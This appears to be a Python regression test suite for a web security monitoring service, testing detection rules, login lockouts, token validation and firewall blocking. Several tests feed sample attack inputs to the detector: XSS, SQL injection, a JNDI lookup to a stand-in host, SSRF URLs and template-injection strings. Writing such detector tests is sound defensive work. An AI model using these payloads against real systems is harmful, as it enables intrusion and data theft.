"""Comprehensive regression tests for P0-P3 hardening fixes."""

from __future__ import annotations

import json
import os
import tempfile
import types
from pathlib import Path
from unittest.mock import AsyncMock, MagicMock, patch

from fastapi import HTTPException  # noqa: E402
import redis.asyncio as redis  # noqa: E402
from security_harness import BaseSecurityTestCase, _ScalarList, app_deps, app_main  # noqa: E402
import app.runtime as app_runtime  # noqa: E402

from app.core.config import Settings, settings  # noqa: E402
from app.core.db import UserAccountModel  # noqa: E402
from app.core.security import create_bearer_token, hash_password, verify_bearer_token  # noqa: E402
from app.engine.detector import DetectionEngine, HttpLogInput, invalidate_rules_cache  # noqa: E402
from app.enforcer.firewall import FirewallEnforcer  # noqa: E402
from app.middleware.http_collector import HttpSecurityCollectorMiddleware  # noqa: E402
from app.routers import auth, firewall, rules, ws  # noqa: E402


def _make_request(
    method: str = "GET",
    path: str = "/api/v1/events",
    *,
    host: str = "198.51.100.10",
    headers: dict[str, str] | None = None,
    query: str = "",
):
    req = MagicMock()
    req.method = method
    req.url = types.SimpleNamespace(path=path, query=query)
    req.client = MagicMock(host=host)
    req.headers = headers or {}
    req.app = app_main.app
    req.state = types.SimpleNamespace()
    req.body = AsyncMock(return_value=b"")
    return req


def _make_rule(
    rid: str,
    attack_type: str,
    *,
    mode: str = "enforce",
    auto_block: bool = True,
    block_request: bool = True,
    enabled: bool = True,
    threshold: int = 5,
):
    return types.SimpleNamespace(
        id=rid,
        name=attack_type,
        attack_type=attack_type,
        threshold_value=1,
        window_seconds=1,
        severity="High",
        enabled=enabled,
        auto_block=auto_block,
        block_request=block_request,
        block_ttl_minutes=30,
        mode=mode,
        anomaly_threshold=threshold,
    )


def _mock_db_with_rules(rule_list: list):
    db = MagicMock()
    db.execute = AsyncMock(return_value=_ScalarList(rule_list))
    db.add = MagicMock()
    db.commit = AsyncMock()
    db.rollback = AsyncMock()
    db.get = AsyncMock(return_value=None)
    db.delete = AsyncMock()
    return db


class P0ToP3RegressionTests(BaseSecurityTestCase):
    # --- P0.3: Nested JSON key XSS / SQLi scanning ---
    async def test_p0_nested_json_keys_are_scanned(self) -> None:
        invalidate_rules_cache()
        engine = DetectionEngine(MagicMock())
        db = _mock_db_with_rules([_make_rule("RULE-XSS-01", "XSS"), _make_rule("RULE-SQLI-01", "SQLi")])
        finding = await engine.inspect_signatures(
            db,
            HttpLogInput(
                source_ip="203.0.113.10",
                method="POST",
                endpoint="/api/v1/profile",
                payload=json.dumps({"nested": {"<script>alert(1)</script>": {"child": "ok"}}}),
            ),
        )
        self.assertIsNotNone(finding)
        assert finding is not None
        self.assertEqual(finding.attack_type, "XSS")

    # --- P1.6: Username rate-limit failure-only & known-good IP lockout exemption ---
    async def test_p1_known_good_ip_exempt_from_lockout_and_username_failure_only(self) -> None:
        mem_set: set[str] = set()
        counters: dict[str, int] = {}

        fake_redis = MagicMock()
        fake_redis.setex = AsyncMock(side_effect=lambda k, _ttl, _v: mem_set.add(k) or True)
        fake_redis.exists = AsyncMock(side_effect=lambda k: 1 if (k in mem_set or counters.get(k, 0) > 0) else 0)
        fake_redis.get = AsyncMock(side_effect=lambda k: str(counters[k]) if k in counters else None)
        fake_redis.zcount = AsyncMock(side_effect=lambda k, _min, _max: counters.get(k, 0))
        fake_redis.eval = AsyncMock(side_effect=lambda _lua, _n, k, *_args: counters.__setitem__(k, counters.get(k, 0) + 1) or counters[k])
        fake_redis.expire = AsyncMock(return_value=True)

        old_redis = app_runtime.redis_client
        app_runtime.redis_client = fake_redis
        try:
            await app_deps._mark_known_good_login_ip("alice", "198.51.100.5")
            self.assertTrue(await app_deps._is_known_good_login_ip("alice", "198.51.100.5"))
            self.assertFalse(await app_deps._is_known_good_login_ip("alice", "203.0.113.77"))

            # Global lockout set for alice
            counters["sentinel:lockout:global:alice"] = 1
            # Known-good IP should pass lockout check
            await app_deps._check_account_lockout("alice", client_ip="198.51.100.5")
            # Unknown IP must be blocked with 423 Locked
            with self.assertRaises(HTTPException) as ctx:
                await app_deps._check_account_lockout("alice", client_ip="203.0.113.77")
            self.assertEqual(ctx.exception.status_code, 423)

            # Checking username rate limit alone (without failures) must NOT increment failure counters
            await app_deps._enforce_auth_username_rate_limit("bob", "198.51.100.9")
            await app_deps._enforce_auth_username_rate_limit("bob", "198.51.100.9")
            self.assertEqual(sum(counters.get(k, 0) for k in counters if k.startswith("sentinel:ratelimit:auth_user_fail:")), 0)

            await app_deps._record_username_login_failure("bob", "198.51.100.9")
            self.assertEqual(sum(counters.get(k, 0) for k in counters if k.startswith("sentinel:ratelimit:auth_user_fail:")), 1)
        finally:
            app_runtime.redis_client = old_redis

    # --- P1.7: Manual block rejects loopback, trusted proxy, and caller IP (HTTP 409) ---
    async def test_p1_manual_block_protects_loopback_and_caller_ip(self) -> None:
        db = _mock_db_with_rules([])
        admin = {"sub": "admin", "role": "admin"}
        req = _make_request("POST", "/api/v1/firewall/block", host="198.51.100.42")
        old_proxies = list(settings.trusted_proxies)
        settings.trusted_proxies = ["172.28.0.13/32"]
        try:
            for ip in ("127.0.0.1", "172.28.0.13", "198.51.100.42"):
                with self.assertRaises(HTTPException) as ctx:
                    await firewall.block_ip(
                        app_deps.BlockIpRequest(ip=ip, layer="WAF Nginx", ttl_minutes=30, reason="test"),
                        request=req,
                        db=db,
                        _admin=admin,
                    )
                self.assertEqual(ctx.exception.status_code, 409, f"Expected 409 for protected IP {ip}")
        finally:
            settings.trusted_proxies = old_proxies

    # --- P1.8: User CRUD 409 duplicate, strong password, self change, last-admin guard, PATCH role, reset ---
    async def test_p1_user_management_lifecycle_and_guards(self) -> None:
        salt, h = hash_password("StrongAdmin!2026")
        admin_row = UserAccountModel(username="soclead", role="admin", salt_b64=salt, password_hash_b64=h, token_version=1)
        users = {"soclead": admin_row}

        db = MagicMock()
        db.get = AsyncMock(side_effect=lambda _model, key: users.get(key))
        db.execute = AsyncMock(side_effect=lambda _stmt: _ScalarList(list(users.values())))
        db.add = MagicMock(side_effect=lambda obj: users.__setitem__(obj.username, obj) if isinstance(obj, UserAccountModel) else None)
        db.delete = AsyncMock(side_effect=lambda obj: users.pop(obj.username, None))
        db.commit = AsyncMock()
        req = _make_request("POST", "/api/v1/users")
        actor = {"sub": "soclead", "role": "admin"}

        # Duplicate -> 409
        with self.assertRaises(HTTPException) as ctx:
            await auth.create_user(
                app_deps.UserCreateRequest(username="soclead", role="analyst", password="AnotherStrongPassword!2026"),
                request=req,
                db=db,
                _admin=actor,
            )
        self.assertEqual(ctx.exception.status_code, 409)

        # Weak/placeholder password rejected -> 400
        with self.assertRaises(HTTPException) as ctx_weak:
            await auth.create_user(
                app_deps.UserCreateRequest(username="newuser1", role="viewer", password="sentinel_dev_password"),
                request=req,
                db=db,
                _admin=actor,
            )
        self.assertEqual(ctx_weak.exception.status_code, 400)

        # Demote last admin -> 400
        with self.assertRaises(HTTPException) as ctx:
            await auth.update_user_role(
                "soclead",
                app_deps.UserRolePatchRequest(role="viewer"),
                request=req,
                db=db,
                _admin=actor,
            )
        self.assertEqual(ctx.exception.status_code, 400)

        # Delete last admin -> 400
        with self.assertRaises(HTTPException) as ctx:
            await auth.delete_user("soclead", request=req, db=db, _admin=actor)
        self.assertEqual(ctx.exception.status_code, 400)

        # Create analyst -> PATCH role -> reset password -> increments token_version
        res_create = await auth.create_user(
            app_deps.UserCreateRequest(username="analyst2", role="analyst", password="ValidAnalystPassword!2026"),
            request=req,
            db=db,
            _admin=actor,
        )
        self.assertTrue(res_create["ok"])
        self.assertEqual(users["analyst2"].token_version, 1)

        await auth.update_user_role("analyst2", app_deps.UserRolePatchRequest(role="viewer"), request=req, db=db, _admin=actor)
        self.assertEqual(users["analyst2"].role, "viewer")
        self.assertEqual(users["analyst2"].token_version, 2)

        await auth.reset_user_password(
            "analyst2",
            app_deps.UserPasswordResetRequest(password="ResetStrongPassword!2026"),
            request=req,
            db=db,
            _admin=actor,
        )
        self.assertEqual(users["analyst2"].token_version, 3)

        # Self password change
        await auth.change_own_password(
            app_deps.SelfPasswordChangeRequest(old_password="ResetStrongPassword!2026", new_password="BrandNewPassword!2026"),
            request=req,
            db=db,
            user={"sub": "analyst2", "role": "viewer"},
        )
        self.assertEqual(users["analyst2"].token_version, 4)

    # --- P1.9: Token iss/aud/kid, rotation via previous_secrets, token_version & DB role ---
    async def test_p1_token_claims_rotation_and_db_version_role(self) -> None:
        old_secret = "old-secret-key-0123456789abcdef0123456789"
        new_secret = "new-secret-key-fedcba9876543210fedcba9876"
        token = create_bearer_token("carol", old_secret, role="admin", key_id="k1", token_version=2)

        claims = verify_bearer_token(token, new_secret, previous_secrets=[old_secret])
        self.assertIsNotNone(claims)
        assert claims is not None
        self.assertEqual(claims["iss"], "appsec-sentinel-api")
        self.assertEqual(claims["aud"], "appsec-sentinel-api")
        self.assertEqual(claims["kid"], "k1")
        self.assertEqual(claims["ver"], 2)

        # Wrong issuer rejected
        self.assertIsNone(verify_bearer_token(token, old_secret, expected_issuer="other-issuer"))
        # Without previous_secrets rejected
        self.assertIsNone(verify_bearer_token(token, new_secret))

        # require_role enforces DB token_version and authoritative DB role
        salt, h = hash_password("CarolStrong!2026")
        db_user = UserAccountModel(username="carol", role="viewer", salt_b64=salt, password_hash_b64=h, token_version=2)
        db = MagicMock()
        db.get = AsyncMock(return_value=db_user)
        fake_redis = MagicMock()
        fake_redis.exists = AsyncMock(return_value=0)
        old_redis = app_runtime.redis_client
        old_sec = settings.soc_token_secret
        old_prev = settings.soc_token_secret_previous
        app_runtime.redis_client = fake_redis
        settings.soc_token_secret = new_secret
        settings.soc_token_secret_previous = old_secret
        try:
            req = _make_request("POST", "/api/v1/rules/RULE-SQLI-01")
            dep_admin = app_deps.require_role("admin")
            # Token claims role=admin, DB says viewer -> MUST deny 403!
            with self.assertRaises(HTTPException) as ctx:
                await dep_admin(
                    request=req,
                    authorization=f"Bearer {token}",
                    db=db,
                    x_service_token=None,
                    x_bff_key_id=None,
                    x_bff_timestamp=None,
                    x_bff_nonce=None,
                    x_bff_signature=None,
                    x_acting_user=None,
                    x_acting_role=None,
                )
            self.assertEqual(ctx.exception.status_code, 403)

            # Bump DB token_version -> even viewer check must fail 401!
            db_user.token_version = 3
            dep_viewer = app_deps.require_role("viewer")
            with self.assertRaises(HTTPException) as ctx:
                await dep_viewer(
                    request=req,
                    authorization=f"Bearer {token}",
                    db=db,
                    x_service_token=None,
                    x_bff_key_id=None,
                    x_bff_timestamp=None,
                    x_bff_nonce=None,
                    x_bff_signature=None,
                    x_acting_user=None,
                    x_acting_role=None,
                )
            self.assertEqual(ctx.exception.status_code, 401)
        finally:
            app_runtime.redis_client = old_redis
            settings.soc_token_secret = old_sec
            settings.soc_token_secret_previous = old_prev

    # --- P1.11: Production defaults & FIM fail-closed 503 ---
    async def test_p1_production_defaults_and_fim_rate_limit_fail_closed(self) -> None:
        prod = Settings(
            app_env="production",
            soc_admin_password="SuperStrongAdminPassword!2026",
            soc_token_secret="0123456789abcdef0123456789abcdef0123456789abcdef",
            fim_agent_token="prod-fim-agent-token-0123456789",
            totp_encryption_key=__import__("base64").urlsafe_b64encode(b"k" * 32).decode("ascii"),
            database_url="postgresql+asyncpg://u:p@db/app",
            redis_url="redis://redis:6379/0",
        )
        self.assertTrue(prod.require_2fa)
        self.assertTrue(prod.fail_closed_on_redis_error)

        broken_redis = MagicMock()
        broken_redis.incr = AsyncMock(side_effect=redis.RedisError("down"))
        broken_redis.eval = AsyncMock(side_effect=redis.RedisError("down"))
        old_redis = app_runtime.redis_client
        old_fail_closed = settings.fail_closed_on_redis_error
        app_runtime.redis_client = broken_redis
        settings.fail_closed_on_redis_error = True
        try:
            with self.assertRaises(HTTPException) as ctx:
                await app_deps._enforce_fim_alert_rate_limit("fim-agent")
            self.assertEqual(ctx.exception.status_code, 503)
        finally:
            app_runtime.redis_client = old_redis
            settings.fail_closed_on_redis_error = old_fail_closed

    # --- P1.12 & Item 5a: _require_internal_or_viewer rejects unauth private/loopback IPs; accepts X-Metrics-Token or BFF/viewer auth ---
    async def test_p1_internal_or_viewer_guard_blocks_external_unauth(self) -> None:
        import hashlib
        import time
        from app.core.security import sign_bff_request

        old_metrics = settings.metrics_token
        old_bff = settings.bff_service_token
        old_redis = app_runtime.redis_client
        try:
            settings.metrics_token = "prod-metrics-scrape-token-2026"
            settings.bff_service_token = "bff-service-secret-metrics-2026"
            fake_redis = MagicMock()
            fake_redis.set = AsyncMock(return_value=True)
            app_runtime.redis_client = fake_redis

            # Public, private, and loopback IPs without X-Metrics-Token or valid auth MUST all be rejected (403)
            for host in ("8.8.8.8", "127.0.0.1", "10.0.0.5", "172.28.0.13"):
                req_unauth = _make_request("GET", "/metrics", host=host)
                with self.assertRaises(HTTPException) as ctx:
                    await app_main._require_internal_or_viewer(req_unauth, authorization=None, x_bff_signature=None, x_metrics_token=None)
                self.assertEqual(ctx.exception.status_code, 403, f"Expected 403 for unauthenticated host={host}")

            # Non-ASCII or wrong X-Metrics-Token -> 403 (never 500)
            req_bad_tok = _make_request("GET", "/metrics", host="127.0.0.1", headers={"x-metrics-token": "tôken-é"})
            with self.assertRaises(HTTPException) as ctx:
                await app_main._require_internal_or_viewer(req_bad_tok, authorization=None, x_bff_signature=None, x_metrics_token="tôken-é")
            self.assertEqual(ctx.exception.status_code, 403)

            # Matching X-Metrics-Token -> allowed
            req_good_tok = _make_request("GET", "/metrics", host="172.28.0.20", headers={"x-metrics-token": settings.metrics_token})
            await app_main._require_internal_or_viewer(req_good_tok, authorization=None, x_bff_signature=None, x_metrics_token=settings.metrics_token)

            # Empty configured metrics_token must reject empty header
            settings.metrics_token = ""
            req_empty = _make_request("GET", "/metrics", host="127.0.0.1", headers={"x-metrics-token": ""})
            with self.assertRaises(HTTPException) as ctx:
                await app_main._require_internal_or_viewer(req_empty, authorization=None, x_bff_signature=None, x_metrics_token="")
            self.assertEqual(ctx.exception.status_code, 403)

            # Valid BFF signed viewer request -> allowed
            now_ts = int(time.time())
            nonce = "0123456789abcdef0123456789abcdef"
            sig = sign_bff_request(
                service_token=settings.bff_service_token,
                method="GET",
                path_with_query="/metrics",
                body_sha256_hex=hashlib.sha256(b"").hexdigest(),
                timestamp=now_ts,
                nonce=nonce,
                acting_user="admin",
                acting_role="viewer",
                key_id="current",
                acting_ver=1,
            )
            req_bff = _make_request(
                "GET",
                "/metrics",
                host="172.28.0.14",
                headers={
                    "x-bff-key-id": "current",
                    "x-bff-timestamp": str(now_ts),
                    "x-bff-nonce": nonce,
                    "x-bff-signature": sig,
                    "x-acting-user": "admin",
                    "x-acting-role": "viewer",
                    "x-acting-ver": "1",
                },
            )
            db_mock = MagicMock()
            db_mock.get = AsyncMock(return_value=None)
            await app_main._require_internal_or_viewer(
                req_bff,
                authorization=None,
                x_bff_signature=sig,
                x_metrics_token=None,
                db=db_mock,
            )
        finally:
            settings.metrics_token = old_metrics
            settings.bff_service_token = old_bff
            app_runtime.redis_client = old_redis

    # --- P2.13: Firewall atomic nginx denylist sync ---
    async def test_p2_nginx_denylist_atomic_sync(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            denylist_path = os.path.join(tmpdir, "blocked_ips.conf")
            old_path = settings.nginx_blocklist_path
            settings.nginx_blocklist_path = denylist_path
            try:
                enforcer = FirewallEnforcer(MagicMock())
                db = _mock_db_with_rules([])
                ok = await enforcer.sync_nginx_denylist(db, include_ips={"203.0.113.88"})
                self.assertTrue(ok)
                content = Path(denylist_path).read_text(encoding="utf-8")
                self.assertIn("deny 203.0.113.88;", content)
            finally:
                settings.nginx_blocklist_path = old_path

    # --- P2.14: block_request=True / auto_block=False returns 403 without IP ban ---
    async def test_p2_block_request_decoupled_from_auto_block(self) -> None:
        invalidate_rules_cache()
        engine = DetectionEngine(MagicMock())
        rule = _make_rule("RULE-SQLI-01", "SQLi", mode="enforce", auto_block=False, block_request=True)
        db = _mock_db_with_rules([rule])
        finding = await engine.inspect_signatures(
            db,
            HttpLogInput(source_ip="203.0.113.5", method="GET", endpoint="/items?id=1' OR '1'='1", payload=""),
        )
        self.assertIsNotNone(finding)
        assert finding is not None
        self.assertTrue(finding.should_block_request)
        self.assertFalse(finding.should_auto_block)

    # --- P2.15: WS max connections & oversized frame ---
    async def test_p2_ws_max_connections_and_oversized_frame(self) -> None:
        old_max = settings.max_ws_connections
        settings.max_ws_connections = 1
        app_deps.active_websockets.clear()
        try:
            dummy = MagicMock()
            app_deps.active_websockets.add(dummy)
            ws_over = MagicMock()
            ws_over.client = MagicMock(host="127.0.0.1")
            ws_over.url = types.SimpleNamespace(scheme="wss")
            ws_over.headers = {}
            ws_over.close = AsyncMock()
            ws_over.accept = AsyncMock()
            await ws.websocket_alerts(ws_over, ticket="t")
            ws_over.close.assert_awaited_once()
            self.assertEqual(ws_over.close.call_args.kwargs["code"], 1013)
            ws_over.accept.assert_not_awaited()

            # Oversized frame (>4096 bytes)
            app_deps.active_websockets.clear()
            ws_big = MagicMock()
            ws_big.client = MagicMock(host="127.0.0.1")
            ws_big.url = types.SimpleNamespace(scheme="wss")
            ws_big.headers = {}
            ws_big.close = AsyncMock()
            ws_big.accept = AsyncMock()
            ws_big.receive_text = AsyncMock(return_value="A" * 5000)
            with patch("app.routers.ws._consume_ws_ticket", AsyncMock(return_value=True)):
                await ws.websocket_alerts(ws_big, ticket="ok")
            ws_big.close.assert_awaited_once()
            self.assertEqual(ws_big.close.call_args.kwargs["code"], 1009)
        finally:
            app_deps.active_websockets.clear()
            settings.max_ws_connections = old_max

    # --- P2.16: Zero _deps_mod / sys.modules["app.deps"] in app/ ---
    def test_p2_no_dynamic_deps_module_lookups(self) -> None:
        app_dir = Path(__file__).resolve().parents[1] / "app"
        for py_file in app_dir.rglob("*.py"):
            text = py_file.read_text(encoding="utf-8")
            self.assertNotIn("_deps_mod(", text, f"Found _deps_mod in {py_file}")
            self.assertNotIn('sys.modules["app.deps"]', text, f"Found sys.modules['app.deps'] in {py_file}")

    # --- P2.17: Rule patch publishes sentinel:rules_invalidate ---
    async def test_p2_rules_patch_publishes_invalidation(self) -> None:
        rule_obj = _make_rule("RULE-SQLI-01", "SQLi")
        db = MagicMock()
        db.get = AsyncMock(return_value=rule_obj)
        db.add = MagicMock()
        db.commit = AsyncMock()
        fake_redis = MagicMock()
        fake_redis.publish = AsyncMock(return_value=1)
        old_redis = app_runtime.redis_client
        app_runtime.redis_client = fake_redis
        try:
            req = _make_request("PATCH", "/api/v1/rules/RULE-SQLI-01")
            res = await rules.update_rule(
                "RULE-SQLI-01",
                app_deps.RulePatchRequest(block_request=False),
                request=req,
                db=db,
                _admin={"sub": "admin", "role": "admin"},
            )
            self.assertTrue(res["ok"])
            self.assertFalse(rule_obj.block_request)
            fake_redis.publish.assert_awaited_once()
            self.assertEqual(fake_redis.publish.call_args.args[0], "sentinel:rules_invalidate")
        finally:
            app_runtime.redis_client = old_redis

    # --- P3.18–19: New attack families & detect_only ---
    async def test_p3_new_signatures_and_detect_only_mode(self) -> None:
        invalidate_rules_cache()
        engine = DetectionEngine(MagicMock())
        rule_list = [
            _make_rule("RULE-SQLI-01", "SQLi"),
            _make_rule("RULE-XSS-01", "XSS"),
            _make_rule("RULE-CMDI-01", "CMDi"),
            _make_rule("RULE-SSRF-01", "SSRF"),
            _make_rule("RULE-NOSQLI-01", "NoSQLi", mode="detect_only", auto_block=False, block_request=False),
            _make_rule("RULE-SSTI-01", "SSTI", mode="detect_only", auto_block=False, block_request=False),
        ]
        db = _mock_db_with_rules(rule_list)
        cases = [
            ("GET", "/items?id=1+UNION(SELECT+1,2)--", "", "SQLi", True),
            ("POST", "/comments", '<a href="java&#x09;script:alert(1)">x</a>', "XSS", True),
            ("POST", "/logs", '{"ua":"${${::-j}${::-n}${::-d}${::-i}:ldap://evil.test/a}"}', "CMDi", True),
            ("POST", "/profile", '{"avatar":"http://evil.com@127.0.0.1/secret"}', "SSRF", True),
            ("POST", "/profile", '{"home":"http://localtest.me:3000/api"}', "SSRF", True),
            ("GET", "/users?username[$ne]=guest", "", "NoSQLi", False),
            ("POST", "/render", '{"tpl":"{% set x = 7*7 %}{{x}}"}', "SSTI", False),
        ]
        for method, ep, pl, expected_type, expected_block in cases:
            finding = await engine.inspect_signatures(
                db, HttpLogInput(source_ip="203.0.113.10", method=method, endpoint=ep, payload=pl)
            )
            self.assertIsNotNone(finding, f"Missed {expected_type}: {ep} {pl}")
            assert finding is not None
            self.assertEqual(finding.attack_type, expected_type)
            self.assertEqual(finding.should_block_request, expected_block)
            if not expected_block:
                self.assertFalse(finding.should_auto_block)

    # --- Control-plane blocked IP returns 403 ---
    async def test_p1_control_plane_blocks_denylisted_ip(self) -> None:
        fake_redis = MagicMock()
        fake_redis.exists = AsyncMock(return_value=1)
        old_redis = app_runtime.redis_client
        app_runtime.redis_client = fake_redis
        sent: list[dict] = []

        async def _send(msg):
            sent.append(msg)

        async def _recv():
            return {"type": "http.request", "body": b"", "more_body": False}

        scope = {
            "type": "http",
            "method": "GET",
            "path": "/api/v1/events",
            "query_string": b"",
            "headers": [],
            "client": ("198.51.100.200", 12345),
        }
        try:
            mw = HttpSecurityCollectorMiddleware(app=AsyncMock(), redis_client=fake_redis)
            await mw(scope, _recv, _send)
            self.assertTrue(sent)
            self.assertEqual(sent[0]["status"], 403)
        finally:
            app_runtime.redis_client = old_redis
